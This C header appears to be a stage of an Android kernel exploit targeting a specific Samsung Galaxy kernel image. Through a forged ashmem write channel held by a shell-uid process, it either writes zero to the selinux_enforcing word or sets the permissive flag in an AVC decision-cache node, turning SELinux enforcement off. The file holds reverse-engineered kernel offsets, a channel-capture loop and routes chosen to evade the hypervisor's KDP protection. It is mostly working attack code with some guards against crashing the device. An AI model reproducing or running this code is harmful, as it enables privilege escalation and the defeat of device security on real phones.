#ifndef PHANTOM_SELINUX_STAGE_H
#define PHANTOM_SELINUX_STAGE_H

#include <errno.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/types.h>
#include <unistd.h>

enum selinux_stage_kind {
  SELINUX_STAGE_NONE = 0,
  SELINUX_STAGE_AVC = 1,
  SELINUX_STAGE_CVE = 2,
};

struct selinux_stage_io {
  void *ctx;
  int (*read8)(void *ctx, uintptr_t addr, uint8_t *out);
  ssize_t (*write)(void *ctx, uintptr_t addr, const void *buf, size_t len);
};

struct selinux_stage_request {
  pid_t pid;
  uid_t caller_uid;
  uid_t channel_owner_uid;
  int has_channel;
  int cve_requested;
  int cve_opt_in;
  int cve_read_only;
  uintptr_t cve_target;
  /*
   * Address inside the RKP/KDP page that holds selinux_enforcing (this image:
   * rkp_init_data, image+0x245D000).  A store to that page resets the phone at
   * EL2, so it must never be attempted.  0 means "page unknown": the guard is
   * then inactive and only the caller's own checks apply.
   */
  uintptr_t kdp_page;
  /*
   * AVC decision-cache node to mark permissive (see
   * selinux_stage_avc_node_flip()).  0 means "no node": the route is off.
   */
  uintptr_t avc_node;
};

struct selinux_stage_result {
  enum selinux_stage_kind kind;
  const char *reason;
  int wrote;
  int i_mode_patch;
  char line[256];
};

static inline int selinux_stage_env_requested(const char *env) {
  return env != NULL;
}

static inline int selinux_stage_env_opt_in(const char *env) {
  return env != NULL && strcmp(env, "1") == 0;
}

static inline int selinux_stage_env_probe(const char *env) {
  return env != NULL && strcmp(env, "read") == 0;
}

/*
 * The gate action for IONSTACK_SELINUX_CVE_STATE:
 *   unset   no gate action (AVC relay only)
 *   read    read the word only, no store
 *   1       make the kernel write 0 (Permissive) through the forged channel
 *   enforce make the kernel write 1 (Enforcing), the restore path
 * Any other value plans nothing.
 */
enum selinux_gate_action {
  SELINUX_GATE_NONE = 0,
  SELINUX_GATE_READ = 1,
  SELINUX_GATE_STORE_ZERO = 2,
  SELINUX_GATE_STORE_ONE = 3,
  SELINUX_GATE_KDP_SAFE = 4,
};

/*
 * Is this address inside the KDP page?  A store there is refused by the
 * hypervisor with a reset, so the stage must not attempt it.
 */
static inline int selinux_target_in_kdp_page(uintptr_t target,
                                             uintptr_t kdp_page) {
  if (target == 0 || kdp_page == 0) return 0;
  return (target & ~(uintptr_t)0xfff) == (kdp_page & ~(uintptr_t)0xfff);
}

static inline enum selinux_gate_action selinux_gate_plan(const char *env) {
  if (env == NULL) return SELINUX_GATE_NONE;
  if (strcmp(env, "read") == 0) return SELINUX_GATE_READ;
  if (strcmp(env, "1") == 0) return SELINUX_GATE_STORE_ZERO;
  if (strcmp(env, "enforce") == 0) return SELINUX_GATE_STORE_ONE;
  /*
   * "kdp-safe": never store the enforcing word.  Use the kernel's own door
   * (open /sys/fs/selinux/enforce, let sel_write_enforce issue RKP cmd 0x60)
   * and/or the AVC-node path in ordinary heap.  Nothing in a KDP page is
   * written, so the phone does not reset.
   */
  if (strcmp(env, "kdp-safe") == 0) return SELINUX_GATE_KDP_SAFE;
  return SELINUX_GATE_NONE;
}

static inline uint8_t selinux_gate_value(enum selinux_gate_action action,
                                         uint8_t before) {
  if (action == SELINUX_GATE_STORE_ZERO) return 0;
  if (action == SELINUX_GATE_STORE_ONE) return 1;
  return before;  /* NONE, READ and KDP_SAFE change nothing */
}

/*
 * SELinux AVC cache, read-only.  Layout derived from this image
 * (vmlinux.elf, SM-G986U1 4.19.113-27095354):
 *
 *   avc_lookup+0x70:  eor w8, w21, w20, lsl #2   ; ssid ^ (tsid << 2)
 *   avc_lookup+0x74:  eor w8, w8, w19, lsl #4    ; ^ (tclass << 4)
 *   avc_lookup+0x78:  and w8, w8, #0x1ff         ; 512 slots
 *   avc_lookup+0x7c:  add x8, x22, w8, uxtw #3   ; avc + 8*slot
 *   avc_lookup+0x80:  ldr x8, [x8, #8]           ; slots[slot].first
 *   avc_lookup+0x88:  sub x0, x8, #0x28          ; node = first - 0x28
 *
 *   avc_lookup+0x100: ldr w8, [x0]      ; node->ae.ssid
 *   avc_lookup+0x108: ldrh w8, [x0, #8] ; node->ae.tclass
 *   avc_lookup+0x110: ldr w8, [x0, #4]  ; node->ae.tsid
 *
 *   avc_has_perm_noaudit+0x50: ldr x0, [x25, #16]  ; selinux_state.avc
 *   avc_has_perm_noaudit+0x68: add x1, x0, #0xc    ; &node->ae.avd
 *   avc_has_perm_noaudit+0x74: ldr w8, [x19]       ; avd.allowed
 *
 * So a node is:
 *   0x00 ssid   (u32)      0x04 tsid   (u32)
 *   0x08 tclass (u16)      0x0c avd.allowed (u32, this is the word the
 *   0x10 avd.auditallow             check tests: requested & ~allowed)
 *   0x14 avd.auditdeny     0x18 avd.seqno   0x1c avd.flags
 *   0x20 xp_node           0x28 list.next   0x30 list.pprev
 * and the bucket head for a key is at avc + 8 + 8*slot.
 *
 * Everything here only reads.  No value can cause a store.
 */
#define SELINUX_AVC_SLOTS 512u
#define SELINUX_AVC_NODE_LIST 0x28u
#define SELINUX_AVC_NODE_AVD 0x0cu
#define SELINUX_AVC_STATE_AVC 0x10u
#define SELINUX_TSID_SELINUX 2u      /* &selinux_state, used by sel_write_enforce */
#define SELINUX_TCLASS_SECURITY 1u
#define SELINUX_PERM_SETENFORCE 0x80u
/*
 * SECURITY__LOAD_POLICY.  Measured from the shipped image: sel_write_load
 * (0xffffff800851437c) calls avc_has_perm with w2 = 0x2 (tsid), w3 = 0x1
 * (tclass) and w4 = 0x10 (requested), so a policy load and a setenforce share
 * one AVC node key (our SID, 2, 1) and differ only in this bit.
 */
#define SELINUX_PERM_LOAD_POLICY 0x10u

static inline uint32_t selinux_avc_hash(uint32_t ssid, uint32_t tsid,
                                       uint32_t tclass) {
  return (ssid ^ (tsid << 2) ^ (tclass << 4)) & (SELINUX_AVC_SLOTS - 1u);
}

struct selinux_avc_io {
  void *ctx;
  int (*read)(void *ctx, uintptr_t addr, void *buf, size_t len);
};

struct selinux_avc_probe_result {
  int found;
  int nodes_seen;
  uint32_t slot;
  uintptr_t avc;
  uintptr_t node;
  uint32_t ssid, tsid, tclass;
  uint32_t allowed, auditallow, auditdeny, flags;
  char line[256];
};

static inline int selinux_avc_read_u32(const struct selinux_avc_io *io,
                                       uintptr_t addr, uint32_t *out) {
  return io->read(io->ctx, addr, out, sizeof(*out)) == (int)sizeof(*out);
}

static inline int selinux_avc_read_u64(const struct selinux_avc_io *io,
                                       uintptr_t addr, uint64_t *out) {
  return io->read(io->ctx, addr, out, sizeof(*out)) == (int)sizeof(*out);
}

/*
 * Liveness of the forged ashmem file_operations table, decided from a syscall
 * the forged table does NOT carry.  Real ashmem answers ASHMEM_GET_SIZE with a
 * size; a forged table has no unlocked_ioctl, so the kernel answers ENOTTY.
 *
 *   rc >= 0           the real table is still in place        -> 0 (dead)
 *   rc < 0, err=ENOTTY nothing handles ioctl: forged table    -> 1 (live)
 *   anything else     unknown                                 -> -1
 *
 * This is the check the probe cannot make: the probe goes through the forged
 * write slot, so a dead table looks the same as an unhappy one.  Pure function
 * on purpose, so the host test can drive both cases.
 */
static inline int selinux_ashmem_live_from_ioctl(long rc, int err) {
  if (rc >= 0) return 0;
  if (err == ENOTTY) return 1;
  return -1;
}

/*
 * W0 is reached from the held page as page + (W0_OFF + SKB_DATA_DELTA), which
 * on this target is page + (0x2220 - 0xe80) = page + 0x13a0.  The identity is
 * fixed by the layout constants and does not depend on how many stages park
 * waiters, so it is written as the derivation, not as a magic number.
 */
#ifndef PHANTOM_W0_PAGE_OFF
#define PHANTOM_W0_PAGE_OFF (0x2220LL - 0xe80LL)
#endif

/* One node as found by the dump: enough to name its key and decision. */
struct selinux_avc_entry {
  uintptr_t node;
  uint32_t tsid, tclass, allowed, auditdeny, flags;
};

/*
 * Dump every cached node that belongs to one SID.  Read-only, like the probe.
 * Used where the object's SID is the policy's choice and cannot be guessed:
 * the walk reports it, the caller then treats one named node.
 * Returns the number of entries written to out (at most max); *seen counts
 * every node looked at.
 */
static inline int selinux_avc_dump_ssid(uintptr_t selinux_state, uint32_t ssid,
                                        const struct selinux_avc_io *io,
                                        struct selinux_avc_entry *out, int max,
                                        int *seen) {
  uint64_t avc = 0, head = 0, next = 0;
  int count = 0;
  if (seen) *seen = 0;
  if (!io || !io->read) return 0;
  if (!selinux_avc_read_u64(io, selinux_state + SELINUX_AVC_STATE_AVC, &avc) ||
      avc == 0) {
    return 0;
  }
  for (uint32_t s = 0; s < SELINUX_AVC_SLOTS; s++) {
    if (!selinux_avc_read_u64(io, (uintptr_t)avc + 8 + (uint64_t)s * 8, &head)) {
      continue;
    }
    uintptr_t node = head ? (uintptr_t)(head - SELINUX_AVC_NODE_LIST) : 0;
    uint32_t hops = 0;
    while (node && hops < 64) {
      uint32_t n_ssid = 0, n_tsid = 0, n_class = 0, aw = 0, ad = 0, fl = 0;
      hops++;
      if (!selinux_avc_read_u32(io, node, &n_ssid) ||
          !selinux_avc_read_u32(io, node + 4, &n_tsid) ||
          !selinux_avc_read_u32(io, node + 8, &n_class)) {
        break;
      }
      n_class &= 0xffffu;
      if (seen) (*seen)++;
      if (n_ssid == ssid && out && count < max) {
        if (!selinux_avc_read_u32(io, node + SELINUX_AVC_NODE_AVD, &aw) ||
            !selinux_avc_read_u32(io, node + SELINUX_AVC_NODE_AVD + 8, &ad) ||
            !selinux_avc_read_u32(io, node + SELINUX_AVC_NODE_AVD + 12, &fl)) {
          break;
        }
        out[count].node = node;
        out[count].tsid = n_tsid;
        out[count].tclass = n_class;
        out[count].allowed = aw;
        out[count].auditdeny = ad;
        out[count].flags = fl;
        count++;
      }
      if (!selinux_avc_read_u64(io, node + SELINUX_AVC_NODE_LIST, &next)) break;
      node = next ? (uintptr_t)(next - SELINUX_AVC_NODE_LIST) : 0;
    }
  }
  return count;
}

/*
 * Walk the bucket for (ssid, tsid, tclass) and report the node's allowed word.
 * Read-only: the only callbacks used are reads.  A zero ssid means "wildcard":
 * with `wildcard` set the first node whose tsid and tclass match is reported,
 * whichever ssid it belongs to, so a run can discover our SID without a store.
 */
static inline int selinux_avc_probe(uintptr_t selinux_state, uint32_t ssid,
                                    uint32_t tsid, uint32_t tclass,
                                    const struct selinux_avc_io *io,
                                    uint32_t max_nodes, int wildcard,
                                    struct selinux_avc_probe_result *out) {
  uint64_t avc = 0, head = 0, next = 0;
  uint32_t n_ssid = 0, n_tsid = 0, n_tclass = 0;
  uint32_t aw = 0, aa = 0, ad = 0, fl = 0;
  uintptr_t node;
  uint32_t s0, s1;

  memset(out, 0, sizeof(*out));
  out->ssid = ssid;
  out->tsid = tsid;
  out->tclass = tclass;
  out->slot = selinux_avc_hash(ssid, tsid, tclass);
  if (!io || !io->read) {
    snprintf(out->line, sizeof(out->line),
             "avc-probe ok=0 reason=no_io probe=read_only");
    return -1;
  }
  if (!selinux_avc_read_u64(io, selinux_state + SELINUX_AVC_STATE_AVC, &avc) ||
      avc == 0) {
    snprintf(out->line, sizeof(out->line),
             "avc-probe ok=0 reason=no_avc state=%016zx probe=read_only",
             (size_t)selinux_state);
    return -1;
  }
  out->avc = (uintptr_t)avc;
  s0 = out->slot;
  s1 = out->slot;
  /* With no ssid to hash, walk every bucket: a hash we cannot compute for an
   * unknown sid cannot select one slot. */
  if (wildcard && ssid == 0) {
    s0 = 0;
    s1 = SELINUX_AVC_SLOTS - 1u;
  }
  for (uint32_t s = s0; s <= s1 && s < SELINUX_AVC_SLOTS; s++) {
    if (!selinux_avc_read_u64(io, (uintptr_t)avc + 8 + (uint64_t)s * 8,
                              &head)) {
      continue;
    }
    node = head ? (uintptr_t)(head - SELINUX_AVC_NODE_LIST) : 0;
    uint32_t hops = 0;
    while (node && hops < max_nodes) {
      hops++;
      out->nodes_seen++;
      if (!selinux_avc_read_u32(io, node, &n_ssid) ||
          !selinux_avc_read_u32(io, node + 4, &n_tsid) ||
          !selinux_avc_read_u32(io, node + 8, &n_tclass)) {
        break;
      }
      n_tclass &= 0xffffu;
      if (n_tsid != tsid || n_tclass != tclass ||
          (!wildcard && n_ssid != ssid)) {
        if (!selinux_avc_read_u64(io, node + SELINUX_AVC_NODE_LIST, &next)) {
          break;
        }
        node = next ? (uintptr_t)(next - SELINUX_AVC_NODE_LIST) : 0;
        continue;
      }
      if (!selinux_avc_read_u32(io, node + SELINUX_AVC_NODE_AVD, &aw) ||
          !selinux_avc_read_u32(io, node + SELINUX_AVC_NODE_AVD + 4, &aa) ||
          !selinux_avc_read_u32(io, node + SELINUX_AVC_NODE_AVD + 8, &ad) ||
          !selinux_avc_read_u32(io, node + SELINUX_AVC_NODE_AVD + 12, &fl)) {
        break;
      }
      out->found = 1;
      out->node = node;
      out->ssid = n_ssid;
      out->slot = s;
      out->allowed = aw;
      out->auditallow = aa;
      out->auditdeny = ad;
      out->flags = fl;
      snprintf(out->line, sizeof(out->line),
               "avc-probe ok=1 slot=%u avc=%016zx node=%016zx ssid=%u tsid=%u "
               "tclass=%u allowed=0x%08x auditallow=0x%08x auditdeny=0x%08x "
               "flags=0x%08x setenforce=0x%08x probe=read_only nodes=%d",
               s, (size_t)avc, (size_t)node, n_ssid, n_tsid, n_tclass, aw, aa,
               ad, fl, aw & SELINUX_PERM_SETENFORCE, (int)out->nodes_seen);
      return 0;
    }
  }
  snprintf(out->line, sizeof(out->line),
           "avc-probe ok=0 reason=miss slot=%u avc=%016zx ssid=%u tsid=%u "
           "tclass=%u nodes=%d probe=read_only",
           out->slot, (size_t)avc, ssid, tsid, tclass, (int)out->nodes_seen);
  return -1;
}

/*
 * The catcher uses this exact loop to acquire control_fd.  The host test
 * supplies fake open/probe/close callbacks, so it runs the same attempt and
 * retry logic as the payload.  The holder is the uid-2000 process that calls
 * this with a59_self_install_fops() already done.
 */
struct selinux_channel_ops {
  void *ctx;
  int (*open_channel)(void *ctx);
  ssize_t (*probe)(void *ctx, int fd, uintptr_t addr, const void *buf,
                   size_t len);
  int (*close_channel)(void *ctx, int fd);
};

struct selinux_channel_holder {
  int control_fd;
  uint64_t attempts;
  int open_errno;
  ssize_t probe;
  int probe_errno;
  int ok;
};

static inline void selinux_channel_capture(
    struct selinux_channel_holder *out, const struct selinux_channel_ops *ops,
    uintptr_t probe_addr, const void *zero, size_t zero_len,
    uint64_t max_attempts, uint64_t retry_us,
    void (*sleep_us)(void *ctx, useconds_t us)) {
  out->control_fd = -1;
  out->attempts = 0;
  out->open_errno = 0;
  out->probe = -1;
  out->probe_errno = 0;
  out->ok = 0;
  if (!ops || !ops->open_channel || !ops->probe || !ops->close_channel) {
    return;
  }
  for (uint64_t i = 1; i <= max_attempts; i++) {
    out->attempts = i;
    int fd = ops->open_channel(ops->ctx);
    out->open_errno = fd < 0 ? errno : 0;
    if (fd >= 0) {
      out->probe = ops->probe(ops->ctx, fd, probe_addr, zero, zero_len);
      out->probe_errno =
          out->probe == (ssize_t)zero_len ? 0 : errno;
      if (out->probe == (ssize_t)zero_len) {
        out->control_fd = fd;
        out->ok = 1;
        return;
      }
      ops->close_channel(ops->ctx, fd);
    }
    if (retry_us && sleep_us) sleep_us(ops->ctx, (useconds_t)retry_us);
  }
}

#include "kdp_target.h"

/*
 * The single enforcing store goes through the shared alias plan: kdp_target.c
 * builds a one-store plan and kdp_flip_execute() issues it through the channel
 * the payload already owns.  The target is the alias the payload resolved; the
 * block descriptor is not readable at EL1, so the descriptor argument is 0 and
 * the kdp_page guard in selinux_stage_cve_write() stays the device-side check.
 */
struct selinux_stage_store_ctx {
  const struct selinux_stage_io *io;
  ssize_t wrote;
};

static inline void selinux_stage_store_byte(uint64_t addr, uint32_t size,
                                           uint32_t value, void *ctx) {
  struct selinux_stage_store_ctx *s = ctx;
  uint8_t b = (uint8_t)value;
  /*
   * The plan describes a 32-bit word store.  The payload's channel and every
   * recorded run store the one byte that holds the flag, so this callback
   * keeps that size; the address is the one the plan computed.
   */
  (void)size;
  s->wrote = s->io->write(s->io->ctx, (uintptr_t)addr, &b, 1);
}

static inline ssize_t selinux_stage_exec_word_write(
    const struct selinux_stage_request *req, const struct selinux_stage_io *io) {
  struct kdp_target t;
  struct kdp_write plan[KDP_MAX_WRITES];
  struct selinux_stage_store_ctx sc;
  unsigned writes = 0;
  int faults = 0;

  t.phys = 0;
  t.alias = req->cve_target;
  t.page = 0;
  t.word = req->cve_target;
  sc.io = io;
  sc.wrote = -1;
  if (kdp_flip_execute(&t, 0, 0, selinux_stage_store_byte, &sc, plan, &writes,
                       &faults) != 0) {
    return -1;
  }
  if (writes != 1) return -1;
  return sc.wrote;
}

static inline void selinux_stage_store_word(uint64_t addr, uint32_t size,
                                            uint32_t value, void *ctx) {
  struct selinux_stage_store_ctx *s = ctx;
  uint32_t v = value;
  (void)size;
  s->wrote = s->io->write(s->io->ctx, (uintptr_t)addr, &v, sizeof(v));
}

static inline int selinux_stage_read_word(const struct selinux_stage_io *io,
                                          uintptr_t addr, uint32_t *out) {
  uint32_t v = 0;
  unsigned i;

  for (i = 0; i < 4; i++) {
    uint8_t b = 0;
    if (!io->read8(io->ctx, addr + i, &b)) return 0;
    v |= (uint32_t)b << (8 * i);
  }
  *out = v;
  return 1;
}

/*
 * AVC decision-cache route: mark the cached decision for this node permissive.
 * avc_denied() (security/selinux/avc.c:1102) returns 0 for a node whose
 * AVD_FLAGS_PERMISSIVE bit is set, even with selinux_enforcing = 1, and then
 * grants the requested bits.  The flag lives in the node, which is slab heap,
 * so no store lands in the KDP page.  The guard is the same rule as for the
 * enforcing word: refuse when the flags word itself is in the KDP page.
 */
static inline int selinux_stage_avc_node_flip(
    const struct selinux_stage_request *req, const struct selinux_stage_io *io,
    struct selinux_stage_result *res) {
  struct kdp_avc_flip f;
  struct kdp_target t;
  struct kdp_write plan[KDP_MAX_WRITES];
  struct selinux_stage_store_ctx sc;
  uintptr_t target = req->avc_node + (uintptr_t)KDP_AVC_NODE_FLAGS_OFF;
  uint32_t before = 0, after = 0;
  unsigned writes = 0;
  int faults = 0;

  res->kind = SELINUX_STAGE_CVE;
  res->wrote = 0;
  res->i_mode_patch = 0;
  if (!io || !io->read8 || !io->write) {
    res->reason = "no_io";
    snprintf(res->line, sizeof(res->line),
             "stage-selinux-avc-node pid=%d uid=%u node=%016zx ok=0 "
             "reason=no_io write=skip i_mode_patch=0",
             (int)req->pid, (unsigned)req->caller_uid,
             (size_t)req->avc_node);
    return -1;
  }
  if (!selinux_stage_read_word(io, target, &before)) {
    res->reason = "read";
    snprintf(res->line, sizeof(res->line),
             "stage-selinux-avc-node pid=%d uid=%u node=%016zx ok=0 "
             "reason=read write=skip i_mode_patch=0",
             (int)req->pid, (unsigned)req->caller_uid,
             (size_t)req->avc_node);
    return -1;
  }
  if (kdp_avc_plan((uint64_t)req->avc_node, req->kdp_page, before, &f) != 0) {
    res->reason = "kdp_page";
    snprintf(res->line, sizeof(res->line),
             "stage-selinux-avc-node pid=%d uid=%u node=%016zx target=%016zx "
             "ok=0 reason=kdp_page kdp_page=%016zx write=skip i_mode_patch=0",
             (int)req->pid, (unsigned)req->caller_uid,
             (size_t)req->avc_node, (size_t)target, (size_t)req->kdp_page);
    return -1;
  }
  t.phys = 0;
  t.alias = 0;
  t.page = 0;
  t.word = f.target;
  sc.io = io;
  sc.wrote = -1;
  if (kdp_flip_execute(&t, f.after, 0, selinux_stage_store_word, &sc, plan,
                       &writes, &faults) != 0 ||
      writes != 1) {
    res->reason = "plan";
    snprintf(res->line, sizeof(res->line),
             "stage-selinux-avc-node pid=%d uid=%u node=%016zx ok=0 "
             "reason=plan write=skip i_mode_patch=0",
             (int)req->pid, (unsigned)req->caller_uid,
             (size_t)req->avc_node);
    return -1;
  }
  res->wrote = sc.wrote == (ssize_t)sizeof(uint32_t);
  if (!selinux_stage_read_word(io, target, &after)) after = 0;
  res->reason = (res->wrote && (after & KDP_AVD_FLAGS_PERMISSIVE)) ? "ok" : "write";
  snprintf(res->line, sizeof(res->line),
           "stage-selinux-avc-node pid=%d uid=%u node=%016zx target=%016zx "
           "flags=%x->%x write=%zd i_mode_patch=0",
           (int)req->pid, (unsigned)req->caller_uid, (size_t)req->avc_node,
           (size_t)target, (unsigned)before, (unsigned)after, sc.wrote);
  return res->wrote ? 0 : -1;
}

static inline int selinux_stage_cve_write(
    const struct selinux_stage_request *req,
    const struct selinux_stage_io *io, struct selinux_stage_result *res) {
  uint8_t before = 0, after = 0, zero = 0;
  ssize_t wrote = -1;

  res->kind = SELINUX_STAGE_CVE;
  res->wrote = 0;
  res->i_mode_patch = 0;
  /*
   * KDP guard: a store into the page that holds selinux_enforcing is refused
   * by the hypervisor and resets the phone.  Refuse it here, before any write
   * callback runs, so no run can arm it by mistake.
   */
  if (selinux_target_in_kdp_page(req->cve_target, req->kdp_page)) {
    res->reason = "kdp_page";
    snprintf(res->line, sizeof(res->line),
             "stage-selinux-cve-word pid=%d uid=%u target=%016zx ok=0 "
             "reason=kdp_page kdp_page=%016zx write=skip i_mode_patch=0",
             (int)req->pid, (unsigned)req->caller_uid,
             (size_t)req->cve_target, (size_t)req->kdp_page);
    return -1;
  }
  if (!io || !io->read8 || !io->write) {
    res->reason = "no_io";
    snprintf(res->line, sizeof(res->line),
             "stage-selinux-cve-word pid=%d uid=%u target=%016zx ok=0 "
             "reason=no_io i_mode_patch=0",
             (int)req->pid, (unsigned)req->caller_uid,
             (size_t)req->cve_target);
    return -1;
  }
  if (!io->read8(io->ctx, req->cve_target, &before)) {
    res->reason = "read";
    snprintf(res->line, sizeof(res->line),
             "stage-selinux-cve-word pid=%d uid=%u target=%016zx ok=0 "
             "reason=read i_mode_patch=0",
             (int)req->pid, (unsigned)req->caller_uid,
             (size_t)req->cve_target);
    return -1;
  }
  if (before == 0) {
    res->reason = "already_permissive";
    snprintf(res->line, sizeof(res->line),
             "stage-selinux-cve-word pid=%d uid=%u target=%016zx before=0 "
             "write=skip after=0 i_mode_patch=0",
             (int)req->pid, (unsigned)req->caller_uid,
             (size_t)req->cve_target);
    return 0;
  }
  if (before != 1) {
    res->reason = "value";
    snprintf(res->line, sizeof(res->line),
             "stage-selinux-cve-word pid=%d uid=%u target=%016zx ok=0 "
             "reason=value before=%u i_mode_patch=0",
             (int)req->pid, (unsigned)req->caller_uid,
             (size_t)req->cve_target, (unsigned)before);
    return -1;
  }

  wrote = selinux_stage_exec_word_write(req, io);
  if (!io->read8(io->ctx, req->cve_target, &after)) after = 0xff;
  res->wrote = wrote == (ssize_t)sizeof(zero);
  res->reason = (res->wrote && after == 0) ? "ok" : "write";
  snprintf(res->line, sizeof(res->line),
           "stage-selinux-cve-word pid=%d uid=%u target=%016zx before=%u "
           "write=%zd after=%u i_mode_patch=0",
           (int)req->pid, (unsigned)req->caller_uid,
           (size_t)req->cve_target, (unsigned)before, wrote, (unsigned)after);
  return (res->wrote && after == 0) ? 0 : -1;
}

/*
 * Read-only probe: read the enforcing word through the same channel and
 * report it.  It has no write call, so no value of the word can cause a
 * store.  This proves the target address before any write is allowed.
 */
static inline int selinux_stage_cve_probe(
    const struct selinux_stage_request *req,
    const struct selinux_stage_io *io, struct selinux_stage_result *res) {
  uint8_t word = 0;

  res->kind = SELINUX_STAGE_CVE;
  res->wrote = 0;
  res->i_mode_patch = 0;
  if (!io || !io->read8) {
    res->reason = "no_io";
    snprintf(res->line, sizeof(res->line),
             "stage-selinux-cve-read pid=%d uid=%u target=%016zx ok=0 "
             "reason=no_io writes=0 i_mode_patch=0",
             (int)req->pid, (unsigned)req->caller_uid,
             (size_t)req->cve_target);
    return -1;
  }
  if (!io->read8(io->ctx, req->cve_target, &word)) {
    res->reason = "read";
    snprintf(res->line, sizeof(res->line),
             "stage-selinux-cve-read pid=%d uid=%u target=%016zx ok=0 "
             "reason=read writes=0 i_mode_patch=0",
             (int)req->pid, (unsigned)req->caller_uid,
             (size_t)req->cve_target);
    return -1;
  }
  res->reason = "read_only";
  snprintf(res->line, sizeof(res->line),
           "stage-selinux-cve-read pid=%d uid=%u target=%016zx word=%u ok=1 "
           "writes=0 i_mode_patch=0",
           (int)req->pid, (unsigned)req->caller_uid,
           (size_t)req->cve_target, (unsigned)word);
  return 0;
}

/*
 * The only process that can own the forged write channel is the catcher that
 * ran a59_self_install_fops() and kept control_fd.  That process is uid 2000.
 * No uid-0 process owns the channel, so uid 0 fails closed before any write.
 */
static inline int selinux_stage_run(
    const struct selinux_stage_request *req,
    const struct selinux_stage_io *io, struct selinux_stage_result *res) {
  if (!res) return -1;
  res->kind = SELINUX_STAGE_NONE;
  res->reason = "none";
  res->wrote = 0;
  res->i_mode_patch = 0;
  res->line[0] = 0;

  if (!req) return -1;
  if (req->caller_uid == 0) {
    res->reason = "no_uid0_write_channel";
    snprintf(res->line, sizeof(res->line),
             "stage-selinux-branch pid=%d uid=0 path=none unsupported=1 "
             "reason=%s i_mode_patch=0 writes=0",
             (int)req->pid, res->reason);
    return -1;
  }
  if (req->caller_uid != 2000) {
    res->reason = "unsupported_uid";
    snprintf(res->line, sizeof(res->line),
             "stage-selinux-branch pid=%d uid=%u path=none unsupported=1 "
             "reason=%s i_mode_patch=0 writes=0",
             (int)req->pid, (unsigned)req->caller_uid, res->reason);
    return -1;
  }
  if (!req->has_channel || req->channel_owner_uid != 2000) {
    res->reason = "no_write_channel";
    snprintf(res->line, sizeof(res->line),
             "stage-selinux-branch pid=%d uid=2000 path=none unsupported=1 "
             "reason=%s i_mode_patch=0 writes=0",
             (int)req->pid, res->reason);
    return -1;
  }
  if (req->avc_node != 0) return selinux_stage_avc_node_flip(req, io, res);
  if (req->cve_requested) {
    if (req->cve_read_only) return selinux_stage_cve_probe(req, io, res);
    if (!req->cve_opt_in) {
      res->reason = "cve_opt_in_required";
      snprintf(res->line, sizeof(res->line),
               "stage-selinux-branch pid=%d uid=2000 path=none refused=1 "
               "reason=%s i_mode_patch=0 writes=0",
               (int)req->pid, res->reason);
      return -1;
    }
    return selinux_stage_cve_write(req, io, res);
  }

  res->kind = SELINUX_STAGE_AVC;
  res->reason = "avc_retry";
  snprintf(res->line, sizeof(res->line),
           "stage-selinux-branch pid=%d uid=2000 path=avc-retry "
           "i_mode_patch=0 dispatch=relay",
           (int)req->pid);
  return 0;
}

#endif
